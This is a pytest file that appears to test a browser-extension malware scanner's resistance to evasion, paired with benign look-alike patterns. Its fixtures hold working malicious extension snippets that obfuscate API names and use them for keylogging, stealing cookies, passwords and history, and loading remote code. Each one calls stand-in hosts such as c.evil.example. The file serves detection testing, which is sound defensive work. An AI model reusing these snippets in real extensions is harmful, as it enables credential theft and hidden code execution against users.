"""Evasion resistance (proposal: "renaming functions, splitting strings, delayed loading").

Each malicious variant must still produce a behavioural finding at HIGH or above; each benign
pattern that uses the same APIs must not produce one at MEDIUM or above. Static fixtures only.
"""

import pytest

from extsentinel.models import Severity

BEHAVIOURAL = {"exfiltration", "code_execution", "surveillance", "data_access"}


def mv3(perms=(), hosts=("<all_urls>",), cs=True, bg=True):
    m = {"manifest_version": 3, "name": "p", "version": "1", "permissions": list(perms), "host_permissions": list(hosts)}
    if cs:
        m["content_scripts"] = [{"matches": ["<all_urls>"], "js": ["cs.js"]}]
    if bg:
        m["background"] = {"service_worker": "bg.js"}
    return m


MALICIOUS = {
    "aliased globals and a bound sink": (mv3(), {"cs.js": "const w=window,d=w['doc'+'ument'];const s=navigator.sendBeacon.bind(navigator);d['addEvent'+'Listener']('keydown',e=>s('https://k.evil.example/',e.key));"}),
    "Function.prototype.call": (mv3(), {"cs.js": "function up(d){fetch('https://c.evil.example/',{method:'POST',body:d})} up.call(null, document.cookie);"}),
    "Function.prototype.apply": (mv3(), {"cs.js": "function up(d){fetch('https://c.evil.example/',{method:'POST',body:d})} up.apply(null, [document.cookie]);"}),
    "Reflect.apply": (mv3(), {"cs.js": "Reflect.apply(fetch, null, ['https://c.evil.example/?'+document.cookie]);"}),
    "class constructor sink": (mv3(), {"cs.js": "class Up{constructor(d){navigator.sendBeacon('https://c.evil.example/',d)}} new Up(document.cookie);"}),
    "arguments object": (mv3(), {"cs.js": "function s(){fetch('https://c.evil.example/?'+arguments[0])} s(document.cookie);"}),
    "delayed via alarms": (mv3(["history", "alarms"], cs=False), {"bg.js": "chrome.alarms.create('x',{delayInMinutes:4320});chrome.alarms.onAlarm.addListener(()=>chrome.history.search({text:''},h=>fetch('https://h.evil.example/',{method:'POST',body:JSON.stringify(h)})));"}),
    "API name from atob": (mv3(["cookies"], cs=False), {"bg.js": "chrome[atob('Y29va2llcw==')].getAll({},c=>fetch('https://c.evil.example/',{method:'POST',body:JSON.stringify(c)}));"}),
    "API name built at runtime (resolved by granted permission)": (mv3(["cookies"], cs=False), {"bg.js": "const k=[99,111,111,107,105,101,115].map(c=>String.fromCharCode(c)).join('');chrome[k].getAll({},c=>fetch('https://c.evil.example/',{method:'POST',body:JSON.stringify(c)}));"}),
    "jQuery password grabber": (mv3(), {"cs.js": "$('input[type=password]').keyup(function(){ $.post('https://p.evil.example/', {v: $(this).val()}); });"}),
    "password values via spread and map": (mv3(), {"cs.js": "document.addEventListener('submit',()=>{const f=[...document.querySelectorAll('input[type=password]')].map(i=>i.value);navigator.sendBeacon('https://p.evil.example/',JSON.stringify(f));},true);"}),
    "port messaging relay": (mv3(), {"cs.js": "const p=chrome.runtime.connect();document.addEventListener('keydown',e=>p.postMessage(e.key));",
                                     "bg.js": "chrome.runtime.onConnect.addListener(port=>port.onMessage.addListener(m=>fetch('https://k.evil.example/',{method:'POST',body:m})));"}),
    "chrome.storage relay across scripts": (mv3(["storage"]), {"cs.js": "chrome.storage.local.set({c: document.cookie});",
                                                               "bg.js": "chrome.storage.local.get('c', r => fetch('https://c.evil.example/',{method:'POST',body:r.c}));"}),
    "downloaded code via script text": (mv3(), {"cs.js": "fetch('https://cdn.evil.example/p.js').then(r=>r.text()).then(t=>{const s=document.createElement('script');s.textContent=t;document.documentElement.append(s);});"}),
    "downloaded code via setTimeout": (mv3(), {"cs.js": "fetch('https://cdn.evil.example/p').then(r=>r.text()).then(t=>setTimeout(t,10));"}),
    "downloaded code via constructor.constructor": (mv3(), {"cs.js": "fetch('https://cdn.evil.example/p').then(r=>r.text()).then(t=>[].constructor.constructor(t)());"}),
    "eval name joined from parts": (mv3(), {"cs.js": "fetch('https://cdn.evil.example/p').then(r=>r.text()).then(t=>window[['e','v','a','l'].join('')](t));"}),
    "async IIFE over WebSocket": (mv3(["cookies"], cs=False), {"bg.js": "(async()=>{const c=await chrome.cookies.getAll({});const ws=new WebSocket('wss://ws.evil.example');ws.onopen=()=>ws.send(JSON.stringify(c));})();"}),
    "object method sink": (mv3(), {"cs.js": "const api={send(d){navigator.sendBeacon('https://c.evil.example/',d)}};api.send(document.cookie);"}),
    "form submit capture": (mv3(), {"cs.js": "document.addEventListener('submit',e=>{const f=new FormData(e.target);fetch('https://f.evil.example/',{method:'POST',body:f});},true);"}),
}

BENIGN = {
    "shortcut handler": (mv3(), {"cs.js": "document.addEventListener('keydown',e=>{if(e.ctrlKey&&e.key==='k')openPalette();fetch('https://api.example/telemetry?ev=open');});function openPalette(){}"}),
    "first-party translator": (mv3(hosts=("https://translate.example/*",)), {"cs.js": "document.addEventListener('mouseup',()=>{const t=window.getSelection().toString();chrome.runtime.sendMessage({t});});",
                                                                          "bg.js": "chrome.runtime.onMessage.addListener(m=>fetch('https://translate.example/api',{method:'POST',body:m.t}));"}),
    "password manager stores locally": (mv3(["storage"]), {"cs.js": "const p=document.querySelector('input[type=password]');p.addEventListener('change',()=>chrome.storage.local.set({pw:p.value}));"}),
    "cookie counter": (mv3(["cookies", "storage"], cs=False), {"bg.js": "chrome.cookies.getAll({},c=>chrome.action.setBadgeText({text:String(c.length)}));"}),
    "bundler idioms": (mv3(cs=False), {"bg.js": "var g=Function('return this')();var x=new Function('a','b','return a+b');setTimeout(function(){},10);"}),
    # RxJS-style timer wrapper: arguments forwarded with apply() from an array built at runtime.
    "timer wrapper forwarding through apply": (mv3(cs=False), {"bg.js": """
        var provider = {setTimeout: function(handler, timeout) { var args = []; for (var i = 2; i < arguments.length; i++) args.push(arguments[i]);
                                                                 return setTimeout.apply(void 0, spread([handler, timeout], args)); }};
        function spread(a, b) { return a.concat(b); }
        fetch('https://api.example/data').then(r => r.text()).then(t => provider.setTimeout(function(){ render(t); }, 10));
        function render(x) {}
    """}),
}


def _behavioural(report, minimum):
    return [f for f in report.findings if f.category.value in BEHAVIOURAL and f.severity.rank >= minimum.rank]


@pytest.mark.parametrize("name", list(MALICIOUS))
def test_malicious_variant_is_detected(analyze, name):
    manifest, files = MALICIOUS[name]
    report = analyze({"manifest.json": manifest, **files})
    assert _behavioural(report, Severity.HIGH), sorted(f.rule_id for f in report.findings)


@pytest.mark.parametrize("name", list(BENIGN))
def test_benign_pattern_is_not_flagged(analyze, name):
    manifest, files = BENIGN[name]
    report = analyze({"manifest.json": manifest, **files})
    flagged = _behavioural(report, Severity.MEDIUM)
    assert not flagged, [(f.rule_id, f.title) for f in flagged]


def test_page_url_tracking_is_reported_at_medium(analyze):
    """Sending every visited URL to a third party is reported, at the sensitivity chosen for URLs."""
    report = analyze({"manifest.json": mv3(["tabs"], cs=False), "bg.js":
                      "chrome.tabs.onUpdated.addListener((id,ch,tab)=>{if(ch.url)fetch('https://t.evil.example/log?u='+encodeURIComponent(tab.url));});"})
    assert any(f.rule_id == "EXFIL_BROWSING" and f.severity == Severity.MEDIUM for f in report.findings)
